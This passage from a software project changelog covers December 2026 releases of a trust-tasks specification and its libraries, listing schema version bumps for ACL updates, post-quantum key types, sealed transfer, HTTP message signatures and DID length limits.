    `acl/update:versionConflict`, nothing written, details carrying the
    current version and entry (the vta/app-state/put pattern). Producers
    computing an amendment from a read SHOULD send it. No `extends`: a 0.4
    consumer would ignore the precondition and write unconditionally.
  - acl/show 0.4 and acl/list 0.5 (framework 0.7.0): return AclEntry 0.4, so a
    reader can name the version it read.
  - Stale references moved to the new versions; auth/oob/redeem/0.4 keeps
    acl/show/0.3 on purpose (its aclEntry pins AclEntry 0.3) and is allowlisted.
  - Regenerated the Rust, TypeScript, Go and Dart bindings.

  acl/grant is not bumped: without `extends` it would move about a hundred
  references, the example applications' pins among them, and with `extends` it
  cannot take the new list bounds. A party that wants to amend an entry it has
  just granted reads it with acl/show/0.4 first.

- **did-management/did**: Rollback 0.2 names the head it was decided against, and register checks an owner update extends the log ([#1605](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1605))

rollback 0.2 requires expectedHeadDigestMultibase, the digest of the head entry
  the requester saw; the host refuses with headMismatch when its head differs,
  atomically with the trim, so a rollback discards exactly what its requester
  saw. Rewriting a published version is kept for key-compromise recovery and
  stated as a hazard. register 0.1 restores the retired publish task's check
  that an owner update extends the log it replaces.



## [0.47.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.46.3...trust-tasks-rs-v0.47.0) — 2026-12-17


### Added

- **rs, ts, go, dart**: A proof may be a proof set, in all four libraries (SPEC §4.7.4) ([#1587](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1587))

Lands on main the change reviewed and merged as #1586, which merged into
  framework-spec/bump after #1584 had already been squashed into main, so it
  never reached main. Cherry-picked unchanged from 67fcefe20.

- **vta/dids/posture/set**: One cryptographic posture per identity: classical, hybrid or pq ([#1581](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1581))

An identity declares one cryptographic posture, and the VTA derives from it
  the post-quantum keys it publishes, the document entries that advertise them
  and what it refuses. This replaces per-key choices (update 1.3/1.4 members,
  keys/add per algorithm, per-service accept edits) that clients, templates and
  VTAs each made, and that other parties each read differently.



### Documentation

- **spec**: Regenerate SPEC.md from the canonical spec at d824927a7456 ([#1584](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1584))

* docs(spec): regenerate SPEC.md from the canonical spec at d824927a7456

  Moves the canonical framework specification pin in `scripts/framework-spec-source.json` from
  `26597aabe140` to `d824927a7456` (canonical `main`) and regenerates SPEC.md from it.

  Canonical changes in this range: https://github.com/trustoverip/dtgwg-trust-tasks-spec/compare/26597aabe1406b9ed8035ff264cc6eadef6149f8...d824927a74569674a4489208279ff2600bc1fc50

  Review the SPEC.md diff as the text trusttasks.org will serve once this merges. If the
  registry build fails on a `/SPEC.md#…` link, update the link or add the old anchor to
  `scripts/framework-spec-legacy-anchors.json` on this branch, then run
  `npm run generate-framework-spec` and commit the result.

  Opened by .github/workflows/framework-spec-bump.yml.



### Specifications

- **messaging/account**: Per-account requirePq opt-in for post-quantum protection ([#1580](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1580))

Adds requirePq (boolean, default false) to messaging/account add, update,
  get and list 0.3 through messaging/_shared/0.5. While it is on, the
  mediator refuses messages for the account that it classifies as classical
  or unencrypted (monitor/event 0.4 rule 11) and sends the sender a DIDComm
  problem report e.p.trust.crypto.pq-required. An unclassifiable message
  (HPKE TSP to a VID with several encryption keys) is not refused. The
  account's own controller may always set or clear it. update and add 0.3
  declare no extends, so a mediator that ignores requirePq refuses the
  request rather than silently leaving the account unprotected. list 0.3
  bounds cursor at 1024.

- **keys**: Post-quantum sealing keys no classical secret determines ([#1575](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1575))

The X-Wing key of keys/_shared CONVENTIONS §7, as vta/webvh/dids/update
  1.2 and 1.3 derive it, is computed from the DID's X25519 key-agreement
  secret. That secret's public key is published beside it, and a quantum
  adversary recovers the secret from it - and with it the X-Wing key - so a
  v2 bundle sealed to such a key is no safer than a v1 one.

  - keys/_shared CONVENTIONS §7.4 (0.2 and 0.4, in place): a sealing key
    MUST NOT be computable from a secret whose public key is classical.
  - keys/_shared/0.4 CONVENTIONS §9: MlKem1024SealedTransferKey2026, an
    ML-KEM-1024 key for sealed transfer v3, apart from the §8 DIDComm key
    (raw key, no multicodec prefix, listed after every X25519 and §8 method).
  - vta/webvh/dids/update/1.4: every post-quantum key is minted by the agent,
    never derived; xwingKeyAgreement replaces a derived X-Wing key;
    mlKem1024SealingKey lists the v3 key; derivedXWingKey and
    sealingKeyNotHeld. It does not extend 1.3, whose xwingKeyAgreement
    derives the key this version withdraws.
  - external/credentials/issue/0.5: seal v3 to a published ML-KEM-1024
    sealed-transfer key ahead of X-Wing and X25519; a caller that publishes
    one refuses anything else.

  Libraries regenerated.



## [0.46.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.46.2...trust-tasks-rs-v0.46.3) — 2026-12-16


### Added

- **keys/sign-http-message**: RFC 9421 HTTP message signatures from a custodian-held key ([#1574](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1574))

Adds keys/sign-http-message/0.1. A producer sends the covered components
  of an HTTP message, each one's identifier and its canonicalised value, and
  the few signature parameters it may choose (label, keyid, nonce, tag,
  lifetime). The custodian checks every component, writes created, expires,
  alg and by default keyid itself, builds the RFC 9421 signature base, signs
  it and returns the Signature-Input and Signature members. The custodian
  signs nothing but a base it built, so the task is not a general oracle,
  and it sees the origin a signature is for.

  - The algorithm comes from the key type: ed25519 -> ed25519,
    p256 -> ecdsa-p256-sha256 (r || s). ML-DSA keys are refused because the
    HTTP Signature Algorithms registry names no ML-DSA algorithm, and x25519
    keys are always refused.
  - Every signature must cover @authority or @target-uri, so it names its
    origin. A custodian may restrict keys to origins, tags and message types.
  - The content is covered by Content-Digest (RFC 9530): sha-256 or sha-512
    only, checked for shape. The content never travels.
  - The worked example is real. It is Ed25519 with RFC 9421's
    test-key-ed25519 over the RFC's test request, so an implementation
    reproduces it byte for byte.

  device/_shared/0.2 Capability gains signHttpMessage, appended.



## [0.46.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.46.1...trust-tasks-rs-v0.46.2) — 2026-12-15


### Specifications

- **device**: Register signAttestation in Capability, appended ([#1571](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1571))

device/_shared/0.2's Capability gains signAttestation, appended after
  credentialPresent so no existing value moves. It is the capability
  vta/dids/attest/0.1 is gated by (VTI Appendix C.2 sign-attestation):
  signing an attestation artefact as a key-role identity the agent holds,
  with every active attestation key, through that task only. Without it a
  device listing carries the capability under ext.

  A released shared schema may gain an appended enum value in place, as
  pcsVoter ([#835](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/835)) and credentialPresent ([#871](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/871)) did, so the component keeps
  its version. All four libraries regenerated.

- **messaging**: Monitor/subscribe 0.3 opts in to monitor/event 0.4 batches ([#1566](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1566))

Consumers dispatch monitor batches on their exact Type URI (the TDK's
  decode_monitor_event and the JS plugin return nothing for an unknown
  one), and the mediator binds the event version to the subscribe version:
  subscribe 0.1 -> event 0.2, subscribe 0.2 -> event 0.3. Event 0.4 ([#1564](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1564))
  therefore needs a subscribe version that asks for it, or every shipped
  console would silently drop every batch.

  messaging/monitor/subscribe 0.3 (extends 0.2): same request and response
  as 0.2. Consumer rule 6 binds subscribe 0.3 -> event 0.4 and requires a
  mediator to keep sending 0.3 batches to 0.2 subscriptions and 0.2 batches
  to 0.1 subscriptions. Producer rule 6: a 0.3 subscriber also reads 0.3
  batches, since a 0.2-only mediator serves its request as 0.2.

  Adds `filter.envelopes` (EnvelopeProtection[]): `_shared/0.4` (unreleased)
  gains MonitorFilter = the 0.3 filter plus `envelopes`. ["classical",
  "unencrypted"] watches for downgrades; unclassified events never match.
  The four carried arrays keep no maxItems, since extends cannot narrow a
  bound; their schema-bounds baseline entries move from _shared/0.3 to 0.4.

  monitor/event 0.4 prose: sent only to subscriptions opened or last
  renewed with subscribe 0.3; drops the claim that older subscribers read
  0.4 batches.

  Regenerates the Rust, TypeScript, Go and Dart bindings.

- **messaging**: Report post-quantum envelope protection (monitor/event 0.4, stats/show 0.2) ([#1564](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1564))

A mediator can classify every DIDComm v2 envelope it handles without
  decrypting it, from the JWE protected-header `alg`: hybrid ML-KEM + ECDH
  algorithms (ECDH-ES/1PU+MLKEM768/1024+A256KW) or classical ECDH. These
  versions let it report that, so a console can show per-message PQC status
  and a running PQC share.

  messaging/_shared/0.4/mediator-ops (new): EnvelopeProtection
  (pqHybrid | classical | unencrypted; absence = unknown), PqKem
  (mlkem768 | mlkem1024), EnvelopeCounts, PqKemCounts, and MonitorEvent
  = the 0.3 MonitorEvent plus optional `envelope` and `pqKem`. Every other
  shape stays in _shared/0.3 and is referenced, not copied.

  messaging/monitor/event 0.4 (extends 0.3): `events` items gain `envelope`
  and `pqKem`, set on `received` and, where known, on the message's later
  events; always the message as it arrived. Weakest layer wins across the
  envelope addressed to the mediator and any JWE it relays. No opt-in, so
  monitor/subscribe is unchanged; 0.2/0.3 subscribers route 0.4 batches.

  messaging/stats/show 0.2 (extends 0.1): `totals.receivedByEnvelope`
  (EnvelopeCounts), `totals.receivedByPqKem` (PqKemCounts), and
  `postQuantum` {supported, kems, advertised, acceptProfile}.

  Regenerates the Rust, TypeScript, Go and Dart bindings.



## [0.46.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.46.0...trust-tasks-rs-v0.46.1) — 2026-12-15


### Specifications

- **sealed-transfer**: V3 recipients over ML-KEM-1024 (mlKem1024Key) ([#1558](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1558))

New versions let a recipient ask for sealed transfer v3: ML-KEM-1024 / HKDF-SHA384 / AES-256-GCM (CNSA 2.0 parameter sets), info `vta-sealed-transfer/v3`, carried as a 1568-byte `mlKem1024Key`:

  - provision/integration 0.5
  - vta/attestation/mnemonic-export 1.3
  - keys/import-wrapping-key 0.3
  - vtc/storage/credentials/recipient 0.4

  A key that fails to decode is an error, never a fallback; a request with both `kemKey` and `mlKem1024Key` is refused (enforced by the provision/integration 0.5 schema; prose-only in mnemonic-export 1.3, which extends 1.2). Published versions are untouched. All four bindings regenerated; `npm run check` passes.

- **keys**: ML-KEM-768 and ML-KEM-1024 key types, messaging role and Multikey publication rule ([#1553](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1553))

* spec(keys): ML-KEM-768 and ML-KEM-1024 key types, messaging role and Multikey publication rule

  `KeyType` gains `mlkem768` and `mlkem1024`, appended at the end of the
  enumeration. Public keys are multicodec `mlkem-768-pub` (0x120c) and
  `mlkem-1024-pub` (0x120d); private keys `mlkem-768-priv` (0x1314) and
  `mlkem-1024-priv` (0x1315), all still draft. ML-KEM-1024 is the parameter
  set CNSA 2.0 requires; ML-KEM-768 is published beside it for transition.

  New shared versions (published ones are not edited):

  - `keys/_shared/0.4`: `key-record` with the two key types. CONVENTIONS.md
    §8 publishes an ML-KEM key as a `Multikey` under `keyAgreement` only, and
    makes a decode or length failure an error: a sender never falls back to
    X25519 or to the other parameter set.
  - `vta/dids/_shared/0.4`: `key-roles` re-pinned; CONVENTIONS.md §2.2 admits
    `mlkem1024` and `mlkem768` for the messaging role beside `x25519`.
  - `vta/_shared/0.12`: `did-template` with both appended to the `algorithms`
    lists.

  New task versions, only those whose wire carries a key type, each extending
  its predecessor:

  - keys: create 0.4, import 0.5, list 0.5, show 0.4, set-exportability 0.4,
    export-secret 0.4. sign, sign-jws and sign-document name no KEM key.
  - vta/dids: create 1.4, keys/add 1.4, keys/list 1.2, keys/rotate 1.3,
    recover 1.4, update 1.3, upgrade 1.3. keys/retire and keys/revoke stay at
    1.2 until a VTA handles a version that names a KEM key.
  - vta/did-templates: create, get, list, update 3.4.

  keys/create 0.4 and vta/dids/keys/add 1.4 carry ML-KEM examples and
  invalid-example fixtures rejecting `mlkem512` and a mis-cased name.

  Bindings regenerated in all four languages.



## [0.46.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.45.4...trust-tasks-rs-v0.46.0) — 2026-12-13


### Added

- **rs**: Replace chrono with std::time and affinidi-time in the public API ([#1556](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1556))

No Rust crate in the workspace names chrono in its API any more:

  - document instants (issuedAt, expiresAt, proof created, retryAfter, and
    every generated format: date-time / date member) are
    affinidi_time::Rfc3339Timestamp / Rfc3339Date, which keep the received
    text;
  - every `now` a caller passes is std::time::SystemTime, every window a
    std::time::Duration;
  - the library reads the clock through affinidi_time::now() (wasm32-safe) or
    issued_at_now(), which still stamps whole seconds UTC.

  trust-tasks-build maps the two formats with typify with_conversion, strips
  string-length/pattern keywords from time strings in the copy typify reads,
  and marks its output ABI_V2 (the runtime re-exports affinidi_time instead of
  chrono). The strict cross-runtime RFC 3339 reader is kept.

  Part of affinidi/affinidi-tdk-rs#1176.

- **acl**: Add acl/lift-revocation, and subjectRevoked in acl/grant 0.4, acl/update 0.4 and acl/swap-key 0.2 ([#1554](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1554))

* feat(acl): add acl/lift-revocation, and subjectRevoked in acl/grant 0.4, acl/update 0.4 and acl/swap-key 0.2

  A maintainer that revoked a subject kept no record of it, so a revoked key
  could be granted again, rotated onto, or written as a hand-off's successor.
  This has happened at a VTA. The VTI specification now has maintainers keep a
  revocation record (VTI-ACL-083 - 089, trustoverip/dtgwg-vti-spec#186). These
  versions carry the refusal and the lift on the wire.

  - acl/grant 0.4, acl/update 0.4 and acl/swap-key 0.2 each add one error
    code, subjectRevoked. A maintainer that keeps revocation records returns
    it for a write that would give a revoked subject authority within its
    revoked scope. Each version extends its predecessor (no member changes,
    every error code kept). The older versions stay.
  - acl/lift-revocation 0.1 is new. It is the only way to remove a record: an
    administrator whose act scope covers the whole record, never the subject,
    audited before the commit. It writes no entry. noRevocationRecord does
    not reveal records outside the caller's scope.

  All four libraries regenerated.



## [0.45.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.45.3...trust-tasks-rs-v0.45.4) — 2026-12-12


### Specifications

- Admit 4,096-character DIDs in vta/dids, persona, did-management, auth, vtc recipient and rooms ([#1552](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1552))

* spec(vta/dids): get and resolve take a DID of up to 4,096 characters

  Applies the registry's DID bound ([#1541](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1541)) to vta/dids/get and
  vta/dids/resolve, so an ML-DSA-65 or ML-DSA-87 did:key (up to 3,552
  characters) can be summarised or resolved.

  - vta/dids/get 0.2: request `did` maxLength 2,048 -> 4,096.
  - vta/dids/resolve 0.2: request `did` maxLength 2,048 -> 4,096 (still a
    DID, not a DID URL); maxDocumentBytes.request 8,192 -> 32,768, since a
    request from an ML-DSA-87 did:key issuer carries that DID, its proof's
    DID URL and an ML-DSA-87 signature beside the DID to resolve.

  Both declare extends 0.1: each change only loosens a bound.

  Bindings regenerated in all four languages.

- **git-ns**: Signing DIDs admit 4,096 characters (git-ns/_shared 0.7) ([#1544](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1544))

git-ns/_shared/0.7 raises Did from 2,048 to 4,096 characters, so an
  ML-DSA-65 or ML-DSA-87 did:key fits. 21 git-ns tasks whose wire reaches Did
  get a new version re-pinned to it. Fourteen declare extends on their
  predecessor. Seven do not, because as the latest versions they now declare
  the cursor or array bounds the schema-bounds baseline excused in their
  predecessors, and that narrows the schema. The response examples that
  carried an older version's Type URI now name their own version, which
  clears 14 spec-examples baseline entries.

  Bindings regenerated in all four languages.

- **messaging/mux**: A mux DID admits 4,096 characters and a proof's verificationMethod 8,192 ([#1542](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1542))

Applies the registry's DID bound ([#1541](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1541)) to the mux family.

  messaging/mux/_shared/0.2 raises MuxDid from 2,048 to 4,096 characters
  and MuxDataIntegrityProof.verificationMethod, a DID URL, from 2,048 to
  8,192, so an ML-DSA-65 or ML-DSA-87 did:key (up to 3,552 characters; its
  DID URL repeats the key, about 7,100) fits. Every other definition is
  0.1's.

  New task versions, each re-pinned to _shared/0.2 and declaring
  extends 0.1: admin-list, admin-revoke, admin-revoke-all, attach,
  connections, detach, event, grant, list, notice, revoke, revoke-all and
  update 0.2. ack names no DID and is not bumped.

  maxDocumentBytes rises to 8 MiB where the longest DIDs no longer fit the
  0.1 bound: admin-list and connections responses, and event, attach and
  grant requests. Their rationales say how.

  Bindings regenerated in all four languages.

- **keys**: Keys/sign-document 0.5 admits ML-DSA-65 and ML-DSA-87 did:key signers ([#1539](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1539))

keys/sign-document 0.5 extends 0.4 and raises the signer DID bound
  (`$defs/Did`, used only by the response's `signerDid`) from 2,048 to 4,096
  characters, so a document can be signed as the did:key of every key type
  the keys family defines. 0.4 refused an ML-DSA-65 or ML-DSA-87 did:key
  signer with failedPrecondition; 0.5 drops that refusal and keeps the one
  for a signer DID longer than the new bound.

  Greatest did:key length per keys family key type (did:key:z + base58btc of
  a two-byte multicodec varint and the public key, all 0xff bytes):
  ed25519 56, x25519 56, p256 (compressed) 57, mldsa44 1,804,
  mldsa65 2,678, mldsa87 3,552. 4,096 admits ML-DSA-87 with 544 characters
  to spare and keeps the member bounded.

  A larger maxLength only loosens a bound, so 0.5 declares extends: "0.4".
  Everything else (request, cryptosuites, proof, error codes, document
  size bounds) is 0.4's; the maxDocumentBytes rationale notes the extra
  did:key bytes still fit within the response bound. 0.4 is superseded by
  0.5 through the lifecycle rule. A new invalid example refuses a 4,097
  character signerDid.

  Bindings regenerated in all four languages.



## [0.45.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.45.2...trust-tasks-rs-v0.45.3) — 2026-12-12


### Specifications

- **keys**: Keys/sign-document 0.4 signs with mldsa44-jcs-2024 and mldsa65-jcs-2024; vta/dids/keys/add 1.3 declares the family codes it reaches ([#1538](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1538))

* spec(keys): keys/sign-document 0.4 signs with mldsa44-jcs-2024 and mldsa65-jcs-2024; vta/dids/keys/add 1.3 declares the family codes it reaches

  keys/sign-document 0.4 succeeds 0.3 and admits the two ML-DSA suites W3C
  Quantum-Resistant Cryptosuites defines, beside 0.3's eddsa-jcs-2022 and
  mldsa87-jcs-2024:

  - mldsa44-jcs-2024 for an mldsa44 key: ML-DSA-44 over the JCS hash data with
    SHA-256 (64 bytes);
  - mldsa65-jcs-2024 for an mldsa65 key: ML-DSA-65 with SHA-384 (96 bytes).

  Both write proofValue base64url without padding (`u`), as the draft's
  DataIntegrityProof section requires for its suites. eddsa-jcs-2022 and
  mldsa87-jcs-2024 keep base58btc (`z`). The encoding is written per suite: the
  proofValue pattern admits either base, and an if/then/else on Proof ties `u`
  to the two W3C ML-DSA suites and `z` to the other two, so a proof in the wrong
  base fails the response schema. The key still decides the suite, the request
  is 0.3's, and 0.3's refusal of a signer DID longer than 2,048 characters stays
  (an ML-DSA-44 did:key fits; ML-DSA-65 and ML-DSA-87 ones do not). No RDFC
  suite is admitted.

  0.3 declined mldsa44 because it fixed every proofValue as base58btc. VTA
  key-role identities need a proof from each ML-DSA attestation key a DID
  publishes (VTI-KEY-222), and TDK 0.10.2 (affinidi-tdk-rs #1231) emits the W3C `u`
  encoding, so 0.4 admits them as the draft defines them.

  0.4 does not declare extends: "0.3". Widening the proofValue pattern and adding
  the if/then/else are not additions the declared-extension rule admits (the
  build refuses the declaration). References to keys/sign-document 0.2 and 0.3
  in keys/sign-jws 0.3 and six vtc/* specs were moved to 0.4 with
  `npm run fix-stale-references`. The casing allowlist names the two suite
  identifiers as W3C Quantum-Resistant Cryptosuites values.

  vta/dids/keys/add 1.3 extends 1.2 and declares the two family codes 1.2 could
  reach but did not declare (CONVENTIONS.md §17): vta/dids:methodNotEligible,
  for a held identity whose method has no eligible profile, and
  vta/dids:assuranceLevelMismatch, for an addition that would render a level-3
  identity at a lower level. Its conformance items say when each is sent. The
  payload schema is 1.2's. vta/dids/update 1.2 and vta/dids/upgrade 1.2 already
  declare both codes and are unchanged.

  Bindings regenerated in all four languages.

- **trust-task-discovery**: 0.5 adds vidForm, whether a party carries VIDs or their SHA-256 ([#1533](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1533))

* spec(trust-task-discovery): 0.5 adds vidForm, whether a party carries VIDs or their SHA-256

  Some specifications let one payload member carry either a VID or a digest
  of it (the messaging family's shared Vid), and leave the choice to an
  agreement. Nothing let a client learn that agreement, so it could not tell
  what to send a mediator or what it would get back. 0.5 adds an optional
  vidForm (vid | sha256) on an expanded supportedTypes entry, with responder
  and discoverer rules. Links in hcp/* move to 0.5; the TSP 0.3 binding and
  the HCP demos keep 0.4, allowlisted.



## [0.45.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.45.1...trust-tasks-rs-v0.45.2) — 2026-12-11


### Specifications

- **keys**: ML-DSA-87 key type and JOSE algorithm, and keys/sign-document 0.3 with mldsa87-jcs-2024 ([#1531](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1531))

* spec(keys): ML-DSA-87 key type and JOSE algorithm, beside ML-DSA-44 and ML-DSA-65

  `KeyType` gains `mldsa87` and `SignAlgorithm` gains `ML-DSA-87`, each appended
  at the end of its enumeration. The basis is RFC 9964, which registers the JOSE
  algorithm `ML-DSA-87` and the JWK key type `AKP`, and the multicodec table's
  `mldsa-87-pub` (0x1212) and `mldsa-87-priv-seed` (0x131c), both still draft.

  W3C Quantum-Resistant Cryptosuites defines no ML-DSA-87 cryptosuite and Trust
  Spanning Protocol defines no ML-DSA-87 binding. This change invents neither:
  the prose that names the ML-DSA-44 suites and the TSP ML-DSA-65 requirement
  says so, and that an `mldsa87` key makes no Data Integrity proof and signs no
  TSP message. It is reached through JOSE.

  New shared versions (published ones are not edited):

  - `keys/_shared/0.3`: `key-record` (`KeyType` + `mldsa87`) and
    `sign-algorithm` (+ `ML-DSA-87`); otherwise 0.2.
  - `vta/dids/_shared/0.3`: `key-roles` re-pinned to `keys/_shared/0.3`;
    CONVENTIONS.md §2.2 admits `mldsa87` for the signing roles; the method
    profiles are carried over unchanged.
  - `vta/_shared/0.11`: `did-template` with `mldsa87` appended to both
    `algorithms` lists and `RoleLayout` from `vta/dids/_shared/0.3`.

  New task versions, only those whose wire carries a key type or algorithm:

  - keys: create 0.3, import 0.4, list 0.4, show 0.3, set-exportability 0.3,
    export-secret 0.3, sign 0.3, sign-jws 0.3 (inline `alg` + `ML-DSA-87`).
    Each declares `extends` its predecessor. rename, revoke, sign-csr,
    sign-document and sign-sshsig name no key type and are not bumped.
  - vta/dids: create 1.3, keys/add 1.2, keys/list 1.1, keys/retire 1.2,
    keys/revoke 1.2, keys/rotate 1.2, recover 1.3, update 1.2, upgrade 1.2.
  - vta/did-templates: create, get, list, update 3.3 (framework 0.6.0).

  The vta/* versions reach request-side arrays that the bounds lint baselined
  against their predecessors, so the new shared versions declare the bounds a
  new version owes (threshold group `participants`/`members` at most 32, role
  layout and template `algorithms` at most 16, `keyRoles` 16, `methods` 32,
  `requiredVars` 64, keys/list's `roles` 16) and the baseline entries are
  removed. A bound added where there was none narrows the schema, so those
  versions do not declare `extends`; vta/dids/update 1.2 does. Prose links to
  the superseded versions were moved with `npm run fix-stale-references`.

  Bindings regenerated in all four languages.



## [0.45.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.45.0...trust-tasks-rs-v0.45.1) — 2026-12-08


### Specifications

- **external**: An X-Wing key-agreement verification method; credentials/issue 0.4 seals v2 to it ([#1519](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1519))

keys/_shared/0.2 CONVENTIONS §7 defines XWingKeyAgreementKey2026: a DID
  verification method under keyAgreement whose publicKeyMultibase is the raw
  1216-byte X-Wing (ML-KEM-768 + X25519) encapsulation key, base58btc, with no
  multicodec prefix because the multicodec table has no X-Wing code yet. A sender
  checks the method (keyAgreement only, controller, exactly 1216 bytes) and never
  falls back to X25519 because an X-Wing method failed.

  external/credentials/issue/0.4 seals the credential with sealed transfer v2 to
  the caller's X-Wing key when its DID document publishes one, else v1 to its
  X25519 key as 0.3 did. A caller that publishes one refuses a v1 answer.
  noKeyAgreement widens to neither kind of key. The bounds are 0.3's: v2's
  per-chunk encapsulation counts inside the sealedCredential bound and
  responseTooLarge.

- **sealed-transfer**: Trust Tasks carry the post-quantum v2 recipient key ([#1518](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1518))

* spec(sealed-transfer): Trust Tasks carry the post-quantum v2 recipient key

  The sealed transfer has a post-quantum v2 (X-Wing, ML-KEM-768 + X25519,
  info `vta-sealed-transfer/v2`), but no Trust Task could name a v2 key, so
  every bundle sent over a Trust Task stayed v1 (X25519), open to
  harvest-now-decrypt-later.

  - provision/integration/0.4 and vta/attestation/mnemonic-export/1.2: the
    request may carry `kemKey`, covered by the request's proof. The answer is
    then sealed with v2, and a requester that sent kemKey refuses a v1 bundle,
    so nothing downgrades it silently.
  - keys/import-wrapping-key/0.2 and vtc/storage/credentials/recipient/0.2: the
    response publishes `kemKey` beside the existing did:key. Everything sealed
    to a wrapping key (keys/import, external account secrets, vault envelopes,
    calendar connector credentials) can move to v2 with no version of its own.
  - keys/import/0.3 drops `privateKeyJwe`, a carrier that could never be
    post-quantum.
  - The v1-only bundle descriptions in external/_shared 0.2, vault/_shared 0.3
    and vtc/storage/credentials/set 0.3 now name v2 too (description only).

- **rooms/keys/present**: 0.3 lets a caller end the leaf earlier and name its grant ([#1514](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1514))

rooms/keys/present 0.3 is 0.2's request and response plus two optional
  request members, per the data-rooms agent-read-limits design (VTI #3130,
  section 5.3).

  - `validUntil` (RFC 3339): an earlier end for the minted leaf. The oracle
    sets the leaf's validUntil to the earliest of it, any policy end for the
    caller in this room (a per-room end time, a leaf-lifetime cap) and its own
    maximum lifetime. A later value changes nothing; the request can only
    narrow. A value at or before the oracle's current time is refused with the
    framework's malformedRequest and nothing is minted.
  - `grantId`: an opaque string, 1 to 128 printable ASCII characters with no
    whitespace, recorded in the oracle's audit record of the presentation and
    otherwise never interpreted. It MUST NOT affect the authorization decision,
    the action conferred or the leaf's lifetime, and is not placed in the
    presentation.

  A client may carry its own grant description under a namespace it controls
  in `ext`; the oracle ignores it and does not verify it. A later optional
  floor member is reserved in prose, not defined.

  The response is unchanged; the leaf's validUntil, and expiresAt when
  present, reflect the narrowing. Security & Privacy covers narrowing-only,
  grantId as untrusted caller data, and clock skew (the host checks the leaf's
  validUntil at every use). The new version adds an Authorization section and
  Request/Response examples, so 0.2's spec-examples baseline entry is removed.

- **keys**: Free-standing key names are unique per owner, and a key out of reach answers as absent ([#1516](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1516))

* spec(keys): free-standing key names are unique per owner, and a key out of reach answers as absent

  keys/_shared 0.2 scopes a free-standing key's keyId to its owner's namespace
  (CONVENTIONS.md §6): the authenticated producer that created or imported it,
  or the custodian's own DID for keys it created on its own account. A key
  bound to a DID document keeps its DID URL, which is unique on its own.
  KeyRecord gains `owner`.

  New versions pin it: keys/{show,revoke,rename,set-exportability,
  export-secret,sign,sign-csr,sign-document,sign-jws,sign-sshsig}/0.2 add an
  optional `keyOwner` (a bare keyId resolves in the producer's own namespace
  only; keyOwner names another and grants nothing), keys/{create,import}/0.2
  create in the producer's namespace, and keys/list/0.3 reports `owner` and
  filters by it.

  Under 0.1 any producer able to create a key could take a name from every
  other producer, and keys:alreadyExists, permissionDenied-versus-notFound,
  keys/show's recommended permissionDenied and export-secret's
  neverExportable each told a producer that a key it could not reach exists.
  The new versions answer a key the producer may not act on exactly as one
  that does not exist; permissionDenied remains for a producer that may not
  use the task at all.



## [0.45.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.44.9...trust-tasks-rs-v0.45.0) — 2026-12-05


### Added

- **hcp**: Management-client get/set; request 0.3 refuses when no Management Client; summary 0.2 per-grant notice delivery ([#1501](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1501))


### Changed

- **rs,ceremony**: Remove unused public API ([#1499](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1499))

- trust-tasks-rs: DiscoveryRegistry::require_ext, the &mut duplicate of
    with_required_ext. Nothing calls it; a registry that declares a required
    ext namespace does so with with_required_ext, which stays.
  - trust-tasks-ceremony: Bindings::is_unbound. Nothing calls it;
    Bindings::unbound and Bindings::vids stay.



### Fixed

- **rs**: Refuse an empty, oversized or non-ASCII document id ([#1507](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1507))


## [0.44.9](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.44.8...trust-tasks-rs-v0.44.9) — 2026-12-04


### Specifications

- **hcp**: Elect and renew for persistent grants; request 0.2 reports the election ([#1497](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1497))

* spec(hcp): elect and renew for persistent grants; request 0.2 reports the election

  hcp/grants/elect/0.1 carries the person's separate election of persistence
  (HCP 6.1.4) from their Management Client, naming the held request, before an
  electBy instant the provider states with the request. A late election is
  refused with electionClosed, a repeat with alreadyElected.

